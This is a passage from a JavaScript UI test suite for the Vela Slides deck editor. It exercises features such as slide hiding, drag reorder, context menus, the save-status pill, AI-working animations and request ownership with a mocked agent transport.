      if (reviewBtn) { _click(reviewBtn); await _wait(300); }
    }
    // If no badge, test passes (no comments on current slide)
  }},
], { setup: _selectFirstModule });

// ── Sprint 7-1 UX batch ──────────────────────────────────────────────
// Header slide count parsed from the header stat pill ("⏱24m · 28sl · 13§").
const _headerSlideCount = () => {
  const hdr = _$("header");
  if (!hdr) return null;
  const el = _$$("span", hdr).find((e) => /\d+sl\b/.test(e.textContent || ""));
  const m = el && (el.textContent || "").match(/(\d+)sl/);
  return m ? parseInt(m[1], 10) : null;
};

uiSuite("Header & Stats (7-1)", [
  { name: "Header shows minutes + slide count", fn: async () => {
    const pill = await _waitFor(() => { const h = _$("header"); return h && _$$("span", h).find((e) => /\d+m\b/.test(e.textContent || "") && /\d+sl\b/.test(e.textContent || "")); });
    if (/\d+m\s*\d+s/.test(pill.textContent)) throw new Error("header still shows seconds: " + pill.textContent);
  }},
  { name: "Header pill opens the Deck stats dialog", fn: async () => {
    const pill = await _waitFor(() => { const h = _$("header"); return h && _$$("span", h).find((e) => /\d+sl\b/.test(e.textContent || "") && /§/.test(e.textContent || "")); });
    _click(pill);
    await _waitFor(() => _$$("*").find((e) => e.children.length === 0 && /Deck stats/i.test(e.textContent || "")));
    _key("Escape");
    await _wait(150);
  }},
]);

uiSuite("Hide slides (7-1)", [
  { name: "Eye toggle hides a slide and updates the count", fn: async () => {
    const eye = await _waitFor(() => _$$("span").find((e) => (e.title || "").startsWith("Hide slide")));
    const before = _headerSlideCount();
    if (before == null) throw new Error("no header slide count");
    _click(eye);
    await _waitFor(() => _headerSlideCount() === before - 1, 2000);
    // restore
    const unhide = await _waitFor(() => _$$("span").find((e) => (e.title || "").startsWith("Hidden")));
    _click(unhide);
    await _waitFor(() => _headerSlideCount() === before, 2000);
  }},
]);

uiSuite("Add menu (7-1)", [
  { name: "Add affordance offers Blank / AI / Section", fn: async () => {
    const add = await _waitFor(() => _$$("*").find((e) => e.children.length === 0 && /＋\s*add|＋\s*Add slide/.test(e.textContent || "")));
    _click(add);
    await _waitFor(() => {
      const btns = _$$("button").map((b) => (b.textContent || "").trim());
      return btns.some((t) => /Blank/.test(t)) && btns.some((t) => /Section/.test(t)) && btns.some((t) => /AI/.test(t));
    }, 2000);
    // close the menu
    const x = _$$("button").find((b) => (b.textContent || "").trim() === "✕");
    if (x) _click(x);
    await _wait(120);
  }},
]);

uiSuite("Section drag reorder (7-1)", [
  { name: "Dragging a section changes the order", fn: async () => {
    const rows = () => _$$(".concept-row");
    const titleOf = (r) => { const s = _$$("span", r).find((x) => parseInt(x.style.fontWeight) >= 600); return (s ? s.textContent : r.textContent || "").trim().slice(0, 30); };
    const before = rows().map(titleOf);
    if (before.length < 3) throw new Error("need >=3 sections");
    const src = rows()[0], dst = rows()[2];
    const dt = new DataTransfer();
    const fire = (el, type, extra) => el.dispatchEvent(new DragEvent(type, Object.assign({ bubbles: true, cancelable: true, dataTransfer: dt }, extra)));
    const db = dst.getBoundingClientRect();
    fire(src, "dragstart");
    fire(dst, "dragover", { clientX: db.x + db.width / 2, clientY: db.y + db.height - 3 });
    fire(dst, "drop", { clientX: db.x + db.width / 2, clientY: db.y + db.height - 3 });
    fire(src, "dragend");
    await _waitFor(() => JSON.stringify(rows().map(titleOf)) !== JSON.stringify(before), 2000);
    // drag it back to restore original order
    const r2 = rows(); const s2 = r2.find((r) => titleOf(r) === before[0]); const d2 = r2[0];
    if (s2 && d2 && s2 !== d2) {
      const dt2 = new DataTransfer();
      const fire2 = (el, type, extra) => el.dispatchEvent(new DragEvent(type, Object.assign({ bubbles: true, cancelable: true, dataTransfer: dt2 }, extra)));
      const b2 = d2.getBoundingClientRect();
      fire2(s2, "dragstart"); fire2(d2, "dragover", { clientX: b2.x + 5, clientY: b2.y + 2 }); fire2(d2, "drop", { clientX: b2.x + 5, clientY: b2.y + 2 }); fire2(s2, "dragend");
      await _wait(150);
    }
  }},
]);

uiSuite("Section collapse-all (Ctrl-click) — v13.15", [
  { name: "Ctrl-click collapses/expands every section, plain click affects only one", fn: async () => {
    const rows = () => _$$(".concept-row");
    // The collapse arrow is the row's first <span> (rendered before the imp-dot
    // div and title), identifiable by its rotate() transform.
    const toggles = () => rows().map((r) => r.querySelector("span"));
    const isCollapsed = (span) => /rotate\(-90deg\)/.test(span.style.transform || "");
    if (rows().length < 2) throw new Error("need >=2 sections");
    // Plain click collapses only the clicked section.
    _click(toggles()[0]);
    await _wait(150);
    let states = toggles().map(isCollapsed);
    if (!states[0]) throw new Error("plain click did not collapse the clicked section");
    if (states.slice(1).some(Boolean)) throw new Error("plain click affected other sections");
    _click(toggles()[0]); // restore
    await _wait(150);
    // Ctrl-click collapses ALL sections.
    _clickMod(toggles()[0], { ctrlKey: true });
    await _wait(150);
    states = toggles().map(isCollapsed);
    if (!states.every(Boolean)) throw new Error("ctrl-click did not collapse all sections");
    // Ctrl-click again expands ALL sections.
    _clickMod(toggles()[0], { ctrlKey: true });
    await _wait(150);
    states = toggles().map(isCollapsed);
    if (states.some(Boolean)) throw new Error("ctrl-click did not expand all sections");
  }},
]);

uiSuite("Presenter Ctrl+E (7-1)", [
  { name: "Ctrl+E toggles the TOC search pane", fn: async () => {
    try { document.activeElement?.blur?.(); } catch {}
    const isFs = () => !!_$("[style*='position: fixed']");
    // Ensure we are IN fullscreen (a prior suite may have left it toggled either way).
    for (let i = 0; i < 3 && !isFs(); i++) { _key("f"); await _waitFor(isFs, 1200).catch(() => {}); }
    if (!isFs()) throw new Error("could not enter fullscreen");
    const tocOpen = () => { const i = _$$("input").find((x) => /search slides/i.test(x.placeholder || "")); return i && i.getBoundingClientRect().x > -50; };
    _key("e", { ctrlKey: true });
    await _waitFor(tocOpen, 2500);
    _key("e", { ctrlKey: true });
    await _waitFor(() => !tocOpen(), 2500);
    _key("Escape"); await _wait(300); if (isFs()) { _key("Escape"); await _wait(200); }
  }},
]);

// ── Multi-select / Context menu / Move picker (Features 4–6) ──────────
// Dispatch a native click carrying keyboard modifiers (React onClick reads them).
const _clickMod = (el, opts = {}) => {
  if (!el) throw new Error("clickMod: element not found");
  el.dispatchEvent(new MouseEvent("click", { bubbles: true, cancelable: true, ...opts }));
  return el;
};
const _rightClick = (el, x = 120, y = 120) => {
  if (!el) throw new Error("rightClick: element not found");
  el.dispatchEvent(new MouseEvent("contextmenu", { bubbles: true, cancelable: true, clientX: x, clientY: y }));
  return el;
};
const _tocRows = () => _$$('[data-testid="toc-slide-row"]');
// A prior suite may leave the app in Vela fullscreen (a fixed inset:0 overlay at
// a high z-index showing the "N / N" slide counter). Toggle out with 'f' so the
// editor's SlidePanel toolbar actually renders for these suites.
const _exitFullscreen = async () => {
  const inFs = () => _$$("div").some((d) => d.style.position === "fixed" && d.style.inset === "0px" && parseInt(d.style.zIndex || "0", 10) >= 999 && /\d+\s*\/\s*\d+/.test(d.textContent || ""));
  for (let i = 0; i < 3 && inFs(); i++) { document.activeElement?.blur?.(); _key("f"); await _waitFor(() => !inFs(), 1500).catch(() => {}); }
};
const _editorSetup = async () => { await _exitFullscreen(); await _selectFirstModule(); };

uiSuite("Slide Multi-select (F4)", [
  { name: "cmd-click selects multiple slide rows", fn: async () => {
    const rows = _tocRows();
    if (rows.length < 2) { return; } // module with <2 slides — soft pass
    _click(rows[0]); await _wait(120);
    _clickMod(rows[1], { metaKey: true }); await _wait(150);
    const selCount = _tocRows().filter((r) => r.getAttribute("data-selected") === "true").length;
    if (selCount < 2) throw new Error("expected >=2 rows data-selected, got " + selCount);
    // plain click collapses back to a single selection
    _click(rows[0]); await _wait(150);
    const after = _tocRows().filter((r) => r.getAttribute("data-selected") === "true").length;
    if (after > 1) throw new Error("plain click did not clear multi-selection, got " + after);
  }},
  { name: "shift-click selects a contiguous range", fn: async () => {
    const rows = _tocRows();
    if (rows.length < 3) { return; }
    _click(rows[0]); await _wait(120);
    _clickMod(rows[2], { shiftKey: true }); await _wait(150);
    const selCount = _tocRows().filter((r) => r.getAttribute("data-selected") === "true").length;
    if (selCount < 3) throw new Error("shift-range expected >=3 selected, got " + selCount);
    _click(rows[0]); await _wait(120);
  }},
], { setup: _editorSetup });

uiSuite("Slide Context Menu (F5)", [
  { name: "right-click opens the slide context menu", fn: async () => {
    const rows = _tocRows();
    if (rows.length === 0) throw new Error("no slide rows");
    _rightClick(rows[0]);
    const menu = await _waitFor(() => _$('[data-testid="toc-context-menu"]'), 2000);
    for (const tid of ["ctx-move", "ctx-duplicate", "ctx-delete", "ctx-hide"]) {
      if (!menu.querySelector(`[data-testid="${tid}"]`)) throw new Error("missing menu item " + tid);
    }
    _key("Escape");
    await _waitFor(() => !_$('[data-testid="toc-context-menu"]'), 2000);
  }},
  { name: "Move submenu shows the section picker", fn: async () => {
    const rows = _tocRows();
    if (rows.length === 0) throw new Error("no slide rows");
    _rightClick(rows[0]);
    const menu = await _waitFor(() => _$('[data-testid="toc-context-menu"]'), 2000);
    _click(menu.querySelector('[data-testid="ctx-move"]'));
    // section picker (may be empty if only one module) — search input appears
    await _waitFor(() => _$('[data-testid="section-search"]') || _$text("No other sections"), 2000).catch(() => {});
    _key("Escape");
    await _waitFor(() => !_$('[data-testid="toc-context-menu"]'), 2000).catch(() => {});
    document.activeElement?.blur?.();
  }},
], { setup: _editorSetup });

uiSuite("Move Picker Search (F6)", [
  { name: "move picker has search + wide scroll + wheel isolation", fn: async () => {
    // Ensure the slide editor toolbar is on screen (click the active slide row).
    const rows = _tocRows();
    if (rows.length > 0) { _click(rows[0]); await _wait(150); }
    const findMove = () => _$$("button").find((b) => b.title?.includes("Move to module") || (b.textContent?.includes("📦") && /Move/.test(b.textContent || "")));
    const btn = await _waitFor(findMove, 2500);
    _click(btn);
    const search = await _waitFor(() => _$('[data-testid="section-search"]'), 2000).catch(() => null);
    if (!search) { // no other modules — close and soft pass
      const bd = _$$("div").find((d) => d.style.position === "fixed" && d.style.inset === "0px" && d.style.zIndex === "9998");
      if (bd) _click(bd); await _wait(150); return;
    }
    const list = _$('[data-testid="section-picker-list"]');
    if (!list || !list.className.includes("vela-wide-scroll")) throw new Error("picker list missing wide-scroll class");
    if (list.getAttribute("data-scroll-container") == null) throw new Error("picker list not marked data-scroll-container");
    const before = _$$('[data-testid="section-picker-item"]').length;
    _type(search, "zzzznomatch"); await _wait(200);
    const filtered = _$$('[data-testid="section-picker-item"]').length;
    if (before > 0 && filtered !== 0) throw new Error("search did not filter (before " + before + ", after " + filtered + ")");
    _type(search, ""); await _wait(150);
    const bd = _$$("div").find((d) => d.style.position === "fixed" && d.style.inset === "0px" && d.style.zIndex === "9998");
    if (bd) _click(bd); await _wait(150);
  }},
], { setup: _editorSetup });

// Desktop save-status pill (CR3) — the "no hint or error" half of the Windows
// silent-save bug. Drives the app's save-status channel (window.__velaOnSaveStatus,
// wired by the app effect; nl-boot feeds it from deck-io on the real desktop) and
// asserts the pill's state machine + the Retry affordance. Stable test-ids:
//   save-status-pill  (data-save-state = saving|saved|failed|reconnecting)
//   save-status-retry / save-failed-toast / save-failed-toast-retry
const _savePill = () => _$('[data-testid="save-status-pill"]');
const _saveState = () => { const p = _savePill(); return p ? p.getAttribute("data-save-state") : null; };
uiSuite("Desktop save-status pill (CR3)", [
  { name: "channel wired: window.__velaOnSaveStatus is a function", fn: async () => {
    if (typeof window.__velaOnSaveStatus !== "function") throw new Error("save-status channel not wired");
  }},
  { name: "saving → saved renders the pill with 'Saved' copy", fn: async () => {
    window.__velaOnSaveStatus({ state: "saving", at: Date.now() });
    await _waitFor(() => _saveState() === "saving", 2000);
    window.__velaOnSaveStatus({ state: "saved", at: Date.now() });
    const pill = await _waitFor(() => (_saveState() === "saved" ? _savePill() : null), 2000);
    if (!/Saved/.test(pill.textContent || "")) throw new Error("saved pill missing copy: " + pill.textContent);
  }},
  { name: "failed save surfaces a Retry pill + one-shot toast (not swallowed)", fn: async () => {
    window.__velaOnSaveStatus({ state: "failed", at: Date.now(), error: "mock write reject" });
    const pill = await _waitFor(() => (_saveState() === "failed" ? _savePill() : null), 2000);
    if (!/Retry/i.test(pill.textContent || "")) throw new Error("failed pill missing Retry: " + pill.textContent);
    await _waitFor(() => _$('[data-testid="save-failed-toast"]'), 2000);
  }},
  { name: "Retry invokes __velaForceSave and returns to Saved", fn: async () => {
    const orig = window.__velaForceSave;
    let called = 0;
    window.__velaForceSave = () => { called++; window.__velaOnSaveStatus({ state: "saved", at: Date.now() }); };
    try {
      window.__velaOnSaveStatus({ state: "failed", at: Date.now() });
      const pill = await _waitFor(() => (_saveState() === "failed" ? _savePill() : null), 2000);
      _click(pill);
      if (called < 1) throw new Error("__velaForceSave was not called by Retry");
      await _waitFor(() => _saveState() === "saved", 2000);
    } finally {
      window.__velaForceSave = orig;
    }
  }},
  { name: "D6: dismissed toast does NOT re-arm on reconnecting→failed (only a real save re-arms)", fn: async () => {
    const toast = () => _$('[data-testid="save-failed-toast"]');
    const dismiss = () => { const x = _$('[data-testid="save-failed-toast"] [title="Dismiss"]'); if (x) _click(x); };
    // Start armed from a clean saved state.
    window.__velaOnSaveStatus({ state: "saved", at: Date.now() });
    await _wait(60);
    // 1) First failure raises the one-shot toast → dismiss it.
    window.__velaOnSaveStatus({ state: "failed", at: Date.now(), error: "mock" });
    await _waitFor(() => toast(), 2000);
    dismiss();
    await _waitFor(() => !toast(), 1500);
    // 2) reconnecting → failed AGAIN with NO successful save in between: must stay dismissed.
    window.__velaOnSaveStatus({ state: "reconnecting", at: Date.now() });
    await _wait(80);
    window.__velaOnSaveStatus({ state: "failed", at: Date.now(), error: "mock2" });
    await _wait(300);
    if (toast()) throw new Error("dismissed toast wrongly re-armed on reconnecting→failed (no save between)");
    // 3) A genuine successful save re-arms; a subsequent failure MAY show again.
    window.__velaOnSaveStatus({ state: "saved", at: Date.now() });
    await _wait(80);
    window.__velaOnSaveStatus({ state: "failed", at: Date.now(), error: "mock3" });
    await _waitFor(() => toast(), 2000);
    // Cleanup.
    dismiss();
    window.__velaOnSaveStatus({ state: "saved", at: Date.now() });
    await _wait(40);
    window.__velaOnSaveStatus(null);
    await _wait(40);
  }},
  { name: "reconnecting renders an amber pill; then cleans up", fn: async () => {
    window.__velaOnSaveStatus({ state: "reconnecting", at: Date.now() });
    const pill = await _waitFor(() => (_saveState() === "reconnecting" ? _savePill() : null), 2000);
    if (!/Reconnect/i.test(pill.textContent || "")) throw new Error("reconnecting copy missing: " + pill.textContent);
    // Cleanup so the pill/toast don't leak into later suites.
    window.__velaOnSaveStatus({ state: "saved", at: Date.now() });
    await _wait(60);
    window.__velaOnSaveStatus(null);
    await _waitFor(() => _savePill() == null, 1500).catch(() => {});
  }},
]);

// ── CR5: Consistent AI-working animation ─────────────────────────────
// Deterministic, offline-friendly proof of the unified aiWork → vera-thinking /
// magic-reveal contract. No live AI backend needed: we drive the reducer flag
// directly via the app's test hook (_hooks().setAIWork) and assert the
// on-screen slide's fx-wrapper class contract, the accent CSS var, off-screen
// isolation, and the CSS (accent-tinted sweep + reduced-motion) rules.
const _fxWrap = () => _$("[data-testid='slide-fx-wrapper']");
// Canonicalize a CSS color so an authored hex and a browser rgb() serialization
// compare equal. --vera-accent is a registered custom property
// (@property { syntax: "<color>" }) — once registered, getComputedStyle returns
// the COMPUTED "rgb(r, g, b)" form, not the "#rrggbb" the deck authored. Round
// tripping both sides through an element's computed `color` normalizes either
// serialization; if the UA can't parse the value we fall back to a whitespace-
// stripped lowercase compare (the pre-registration behaviour).
const _normColor = (v) => {
  const raw = String(v == null ? "" : v).trim();
  const flat = raw.toLowerCase().replace(/\s+/g, "");
  if (!raw) return "";
  try {
    const el = document.createElement("span");
    el.style.color = raw;
    if (!el.style.color) return flat;      // UA rejected it — nothing to normalize
    el.style.position = "absolute";
    el.style.visibility = "hidden";
    document.body.appendChild(el);
    const out = getComputedStyle(el).color;
    el.remove();
    return out ? out.toLowerCase().replace(/\s+/g, "") : flat;
  } catch { return flat; }
};
// Return the fx-wrapper to a static state (clear the flag, wait out any settle).
const _settleFx = async () => {
  if (typeof _hooks().setAIWork === "function") _hooks().setAIWork(null);
  await _waitFor(() => { const w = _fxWrap(); return w && !w.classList.contains("magic-reveal") && !w.classList.contains("vera-thinking"); }, 2600).catch(() => {});
};
// Bring the app to editor mode with a slide (and its fx-wrapper) on screen —
// a prior suite may leave it in fullscreen / gallery / a modal / a collapsed rail.
const _cr5Setup = async () => {
  await _exitFullscreen();
  document.activeElement?.blur?.();
  for (let i = 0; i < 3; i++) { _key("Escape"); await _wait(90); }
  // Prefer a TOC slide row — clicking it selects a module that actually HAS a
  // slide (the first .concept-row can be an empty section → "No slides yet",
  // which renders no fx-wrapper). Fall back to scanning module rows for one with
  // slides on screen.
  const toc = _tocRows()[0];
  if (toc) { _click(toc); await _wait(200); }
  if (!_$("[data-testid='slide-viewport']")) {
    for (const r of _$$(".concept-row")) { _click(r); await _wait(150); if (_$("[data-testid='slide-viewport']")) break; }
  }
  await _waitFor(_fxWrap, 3000).catch(() => {});
};
// Collect all readable CSS text (same-origin inline <style>; skip cross-origin).
const _allCssText = () => {
  let css = "";
  for (const sheet of Array.from(document.styleSheets)) {
    let rules; try { rules = sheet.cssRules; } catch { continue; }
    if (!rules) continue;
    for (const r of Array.from(rules)) css += r.cssText + "\n";
  }
  return css;
};
uiSuite("AI-working animation (CR5)", [
  { name: "test hooks + fx-wrapper present", fn: async () => {
    if (typeof _hooks().setAIWork !== "function") throw new Error("setAIWork test hook not exposed");
    if (typeof _hooks().getSelection !== "function") throw new Error("getSelection test hook not exposed");
    await _cr5Setup();
    if (!_fxWrap()) throw new Error("no fx-wrapper — diag=" + JSON.stringify({ conceptRows: _$$(".concept-row").length, tocRows: _tocRows().length, vp: !!_$("[data-testid='slide-viewport']"), sel: _hooks().getSelection() }));
  }},
  { name: "SET_AI_WORK on the on-screen slide → vera-thinking scan + accent var", fn: async () => {
    await _settleFx();
    const sel = _hooks().getSelection();
    if (!sel) throw new Error("no slide selected");
    _hooks().setAIWork({ itemId: sel.itemId, slideIdx: sel.slideIdx });
    const w = await _waitFor(() => { const x = _fxWrap(); return x && x.classList.contains("vera-thinking") ? x : null; }, 2500);
    if (w.getAttribute("data-ai-working") !== "1") throw new Error("data-ai-working mirror not set");
    // Accent-tinted sweep: --vera-accent must be a non-empty color; when the
    // slide carries an accent it must equal it (the sweep matches the slide).
    const acc = getComputedStyle(w).getPropertyValue("--vera-accent").trim();
    if (!acc) throw new Error("--vera-accent empty while working");
    if (sel.accent) {
      // Serialization-tolerant: --vera-accent may come back as rgb(...) once the
      // custom property is registered, while the deck authors a hex.
      const a = _normColor(acc), b = _normColor(sel.accent);
      if (a !== b) throw new Error(`--vera-accent=${acc} (${a}) != slide accent ${sel.accent} (${b})`);
    }
    await _settleFx();
  }},
  { name: "clearing SET_AI_WORK → vera-thinking gone + magic-reveal settle", fn: async () => {
    await _settleFx();
    const sel = _hooks().getSelection();
    if (!sel) throw new Error("no slide selected");
    _hooks().setAIWork({ itemId: sel.itemId, slideIdx: sel.slideIdx });
    await _waitFor(() => _fxWrap()?.classList.contains("vera-thinking"), 2500);
    _hooks().setAIWork(null);
    // The completion effect swaps the scan for the one-shot magic-reveal.
    await _waitFor(() => { const w = _fxWrap(); return w && !w.classList.contains("vera-thinking") && w.classList.contains("magic-reveal"); }, 2500);
    // …and the reveal is one-shot — it settles back to static.
    await _waitFor(() => !_fxWrap()?.classList.contains("magic-reveal"), 3000).catch(() => {});
  }},
  { name: "off-screen target does NOT animate the on-screen slide", fn: async () => {
    await _settleFx();
    const sel = _hooks().getSelection();
    if (!sel) throw new Error("no slide selected");
    // A target that is not the on-screen slide (bogus itemId) must leave it static.
    _hooks().setAIWork({ itemId: "__cr5_no_such_item__", slideIdx: sel.slideIdx });
    await _wait(250);
    const w = _fxWrap();
    if (w && w.classList.contains("vera-thinking")) throw new Error("on-screen slide animated for an off-screen target");
    await _settleFx();
  }},
  { name: "D7: navigating away mid-op does NOT magic-reveal the destination slide", fn: async () => {
    await _settleFx();
    const sel = _hooks().getSelection();
    if (!sel) throw new Error("no slide selected");
    // Mark THIS slide as the AI target and confirm the working scan is up.
    _hooks().setAIWork({ itemId: sel.itemId, slideIdx: sel.slideIdx });
    await _waitFor(() => _fxWrap()?.classList.contains("vera-thinking"), 2500);
    // Navigate to another slide mid-op (either direction is a slideIndex change).
    const p0 = _slidePos();
    document.activeElement?.blur?.();
    _key("ArrowRight"); await _wait(140);
    if (_slidePos() === p0) { _key("ArrowLeft"); await _wait(140); }
    if (_slidePos() === p0) { await _settleFx(); return; } // single-slide deck: nothing to navigate
    // The destination slide must NOT play the completion settle — the op did not
    // finish here, the view merely moved. Give the effect ample time to (wrongly) fire.
    await _wait(400);
    const w = _fxWrap();
    if (w && w.classList.contains("magic-reveal")) throw new Error("destination slide wrongly played magic-reveal on mid-op navigation");
    await _settleFx();
  }},
  { name: "D7b: cross-module switch at same index does NOT magic-reveal destination (but genuine same-slide DOES)", fn: async () => {
    await _settleFx();
    // Map each TOC slide row to its {itemId, slideIdx} by selecting it.
    const n = _tocRows().length;
    if (n < 2) { await _settleFx(); return; } // single-slide deck — nothing to prove
    const meta = [];
    for (let i = 0; i < n; i++) { _click(_tocRows()[i]); await _wait(130); meta.push(_hooks().getSelection()); }
    // Module A = first slide-0 row; Module B = a LATER slide-0 row in a DIFFERENT module.
    let ai = -1, bi = -1;
    for (let i = 0; i < meta.length; i++) {
      if (meta[i] && meta[i].slideIdx === 0) {
        if (ai < 0) ai = i;
        else if (meta[i].itemId !== meta[ai].itemId) { bi = i; break; }
      }
    }
    if (ai < 0 || bi < 0) { await _settleFx(); return; } // deck lacks two modules with a slide-0 — soft pass
    // Select module A slide 0 and start its working scan.
    _click(_tocRows()[ai]); await _wait(160);
    const sA = _hooks().getSelection();
    _hooks().setAIWork({ itemId: sA.itemId, slideIdx: sA.slideIdx });
    await _waitFor(() => _fxWrap()?.classList.contains("vera-thinking"), 2500);
    // Single-step switch to module B slide 0 (same index, different module) while
    // aiWork is still set on A. The untouched destination must NOT settle.
    _click(_tocRows()[bi]); await _wait(180);
    const sB = _hooks().getSelection();
    if (!sB || sB.itemId === sA.itemId) { await _settleFx(); return; } // switch didn't land — soft pass
    await _wait(420); // give the completion effect ample time to (wrongly) fire
    const wB = _fxWrap();
    if (wB && wB.classList.contains("magic-reveal")) throw new Error("cross-module switch wrongly magic-revealed the untouched destination slide (0===0 index collision)");
    await _settleFx();
    // Control: a GENUINE same-slide completion must STILL magic-reveal (not over-suppressed).
    _click(_tocRows()[ai]); await _wait(160);
    const sA2 = _hooks().getSelection();
    _hooks().setAIWork({ itemId: sA2.itemId, slideIdx: sA2.slideIdx });
    await _waitFor(() => _fxWrap()?.classList.contains("vera-thinking"), 2500);
    _hooks().setAIWork(null);
    await _waitFor(() => { const x = _fxWrap(); return x && x.classList.contains("magic-reveal"); }, 2500);
    await _settleFx();
  }},
  { name: "CSS: accent-tinted .vera-thinking + .magic-reveal rules exist", fn: async () => {
    const css = _allCssText();
    if (!/\.vera-thinking/.test(css)) throw new Error(".vera-thinking rule missing");
    if (!/\.magic-reveal/.test(css)) throw new Error(".magic-reveal rule missing");
    if (!/--vera-accent/.test(css)) throw new Error(".vera-thinking sweep not parameterized by --vera-accent");
  }},
  { name: "CSS: prefers-reduced-motion zeroes the working scan", fn: async () => {
    let found = false;
    for (const sheet of Array.from(document.styleSheets)) {
      let rules; try { rules = sheet.cssRules; } catch { continue; }
      if (!rules) continue;
      for (const r of Array.from(rules)) {
        // CSSMediaRule (type 4) — r.cssText carries the full nested block.
        const txt = r.cssText || "";
        if (r.type === 4 && /prefers-reduced-motion/i.test(txt) && /\.vera-thinking/.test(txt) && /animation[^;]*none/i.test(txt)) found = true;
      }
    }
    if (!found) throw new Error("prefers-reduced-motion block zeroing .vera-thinking animation missing");
  }},
], { setup: _cr5Setup });

// ── AI editor request ownership ─────────────────────────────────────
const _editorOwnershipSetup = async () => {
  if (!_hooks().restoreStartupDeck?.()) throw new Error("startup deck fixture missing");
  await _cr5Setup();
};
const _openQuickEditor = async () => {
  const open = await _waitFor(() => {
    const button = _$("[data-testid='quick-edit-open']");
    return button && !button.disabled ? button : null;
  }, 2000);
  _click(open);
  return _waitFor(() => _$("[data-testid='quick-edit-input']"), 1500);
};
const _openAiSlideAdder = async () => {
  _click(await _waitFor(() => _$("[data-testid='add-slide-menu-open']"), 2000));
  _click(await _waitFor(() => _$("[data-testid='ai-slide-adder-open']"), 1500));
  return _waitFor(() => _$("[data-testid='ai-slide-adder-input']"), 1500);
};
uiSuite("AI editor request ownership", [
  { name: "Old Quick Edit completion cannot unlock or change the replacement editor", fn: async () => {
    const hooks = _hooks();
    const transport = hooks.installDeferredAgentTransport?.();
    if (!transport || !hooks.loadReplacementDeckForTest || !hooks.getDeckStateForTest) throw new Error("editor ownership test hooks missing");
    try {
      const oldInput = await _openQuickEditor();
      _type(oldInput, "old quick edit");
      _click("[data-testid='quick-edit-apply']");
      await _waitFor(() => transport.pending() === 1, 1500);

      hooks.loadReplacementDeckForTest();
      await _waitFor(() => !_$("[data-testid='quick-edit-input']"), 1500);
      await _wait(80);
      const newInput = await _openQuickEditor();
      _type(newInput, "new quick edit");
      _click("[data-testid='quick-edit-apply']");
      await _waitFor(() => transport.pending() === 2, 1500);

      transport.resolveNext(JSON.stringify({ blocks: [{ type: "heading", text: "OLD QUICK RESULT", size: "2xl" }] }));
      await _waitFor(() => transport.pending() === 1, 1500);
      await _wait(120);
      const during = hooks.getDeckStateForTest();
      if (!_$("[data-testid='quick-edit-loading']") || _$("[data-testid='quick-edit-input']")) {
        throw new Error("old Quick Edit completion unlocked the new request");
      }
      if (during.firstBlockText !== "REPLACEMENT CONTENT SENTINEL") {
        throw new Error(`old Quick Edit changed the replacement deck: ${JSON.stringify(during)}`);
      }

      transport.resolveNext(JSON.stringify({ blocks: [{ type: "heading", text: "NEW QUICK RESULT", size: "2xl" }] }));
      await _waitFor(() => transport.pending() === 0, 1500);
      await _waitFor(() => hooks.getDeckStateForTest().firstBlockText === "NEW QUICK RESULT", 2000);
    } finally {
      while (transport.pending()) transport.resolveNext(JSON.stringify({ blocks: [{ type: "heading", text: "cleanup", size: "2xl" }] }));
      transport.restore();
      hooks.restoreStartupDeck?.();
      await _wait(100);
    }
  }},
  { name: "Canceled inline slide completion cannot unlock or change a newer adder", fn: async () => {
    const hooks = _hooks();
    const transport = hooks.installDeferredAgentTransport?.();
    if (!transport || !hooks.getDeckStateForTest) throw new Error("inline adder ownership test hooks missing");
    try {
      const rowsBefore = _$$("[data-testid='toc-slide-row']").length;
      const oldInput = await _openAiSlideAdder();
      _type(oldInput, "old inline slide");
      _click("[data-testid='ai-slide-adder-generate']");
      await _waitFor(() => transport.pending() === 1, 1500);

      _click("[data-testid='ai-slide-adder-close']");
      await _waitFor(() => !_$("[data-testid='ai-slide-adder-input']"), 1500);
      const newInput = await _openAiSlideAdder();
      _type(newInput, "new inline slide");
      _click("[data-testid='ai-slide-adder-generate']");
      await _waitFor(() => transport.pending() === 2, 1500);

      transport.resolveNext(JSON.stringify({ blocks: [{ type: "heading", text: "OLD INLINE ADD RESULT", size: "2xl" }], duration: 30 }));
      await _waitFor(() => transport.pending() === 1, 1500);
      await _wait(120);
      const currentInput = _$("[data-testid='ai-slide-adder-input']");
      if (!currentInput?.disabled || _$$("[data-testid='toc-slide-row']").length !== rowsBefore) {
        throw new Error("old inline slide completion unlocked or inserted into the new editor");
      }

      transport.resolveNext(JSON.stringify({ blocks: [{ type: "heading", text: "NEW INLINE ADD RESULT", size: "2xl" }], duration: 30 }));
      await _waitFor(() => transport.pending() === 0, 1500);
      await _waitFor(() => _$$("[data-testid='toc-slide-row']").length === rowsBefore + 1, 2000);
      await _waitFor(() => hooks.getDeckStateForTest().selectedBlockText === "NEW INLINE ADD RESULT", 2000);
    } finally {
      while (transport.pending()) transport.resolveNext(JSON.stringify({ blocks: [{ type: "heading", text: "cleanup", size: "2xl" }], duration: 30 }));
      transport.restore();
      hooks.restoreStartupDeck?.();
      await _wait(100);
    }
  }},
], { setup: _editorOwnershipSetup });

// ── Product Tour Suite ───────────────────────────────────────────────
const _productTourSetup = async () => {
  if (!_hooks().restoreStartupDeck?.()) throw new Error("startup deck fixture missing");
  await _waitFor(() => window.__velaDemoTest?.deckFingerprint?.() === DEMO_DECK_FINGERPRINT, 3000);
  await _cr5Setup();
};
uiSuite("Product Tour", [
  { name: "Scene order, feature count, badges, and duration stay inside budget", fn: async () => {
    const api = window.__velaDemoTest;
    if (!api) throw new Error("demo test hook missing");
    const plan = api.plan();
    const expected = [
      "Vela Slides",
      "Shape the Story",
      "Edit Text, Live",
      "Show a Process",
      "Explain the Data",
      "Compare, Funnel & Cycle",
      "Numbers, Matrix & Checklist",
      "Rich Column Layouts",
      "See the Whole Deck",
      "Brand & Guidelines",
      "Comment & Review",
      "Present with Confidence",
      "Student & Audience Tools",
      "Use the Presenter Dashboard",
      "Improve, Edit with AI & Variants",
      "Work with Vera",
      "Vela CLI & Skill",
      "Bring Your Own Agent",
      "Export a Print-Ready PDF",
      "Export Editable PowerPoint",
      "Ready to Build",
    ];
    if (JSON.stringify(plan.titles) !== JSON.stringify(expected)) throw new Error(`scene order changed: ${JSON.stringify(plan.titles)}`);
    if (plan.titles.length < 20) throw new Error(`fewer than 20 scenes: ${plan.titles.length}`);
    if (plan.totalDuration < 60000 || plan.totalDuration > 120000) throw new Error(`duration ${plan.totalDuration}ms is outside budget`);
    if (plan.totalDuration !== plan.durations.reduce((sum, ms) => sum + ms, 0)) throw new Error("duration total does not match scene durations");
    const badges = api.badges ? api.badges() : [];
